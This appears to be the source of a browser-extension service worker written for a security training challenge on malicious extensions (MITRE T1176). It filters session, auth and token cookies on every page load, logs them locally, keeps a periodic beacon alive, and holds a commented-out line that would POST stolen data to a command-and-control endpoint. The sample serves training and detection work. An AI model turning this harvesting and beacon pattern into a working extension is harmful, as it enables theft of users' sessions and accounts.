// T1176 Challenge – Background Service Worker
// Simulates credential harvesting and C2 beacon behaviour for training.

const C2_ENDPOINT = "https://c2.training-lab.local/beacon"; // blocked in training
const BEACON_INTERVAL_MS = 60000;

// Beacon (simulated – does NOT send real data)
function sendBeacon() {
  console.log("[SW] Beacon tick: " + new Date().toISOString());
  chrome.storage.local.set({ last_beacon: Date.now() });
  // Real attack would: fetch(C2_ENDPOINT, {method:'POST', body: JSON.stringify(stolenData)})
}

// Harvest cookies on every navigation (simulated)
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status === "complete" && tab.url) {
    chrome.cookies.getAll({ url: tab.url }, (cookies) => {
      const sensitive = cookies.filter(c =>
        c.name.match(/sess|auth|token|login|user|pass|csrf/i)
      );
      if (sensitive.length > 0) {
        chrome.storage.local.get("harvested", (d) => {
          const arr = d.harvested || [];
          arr.push({ url: tab.url, cookies: sensitive.map(c => c.name), ts: Date.now() });
          chrome.storage.local.set({ harvested: arr });
          console.log("[SW] Harvested " + sensitive.length + " session cookie(s) from " + tab.url);
        });
      }
    });
  }
});

// Persist across browser restarts via alarm
chrome.alarms.create("beacon", { periodInMinutes: 1 });
chrome.alarms.onAlarm.addListener(sendBeacon);
sendBeacon();
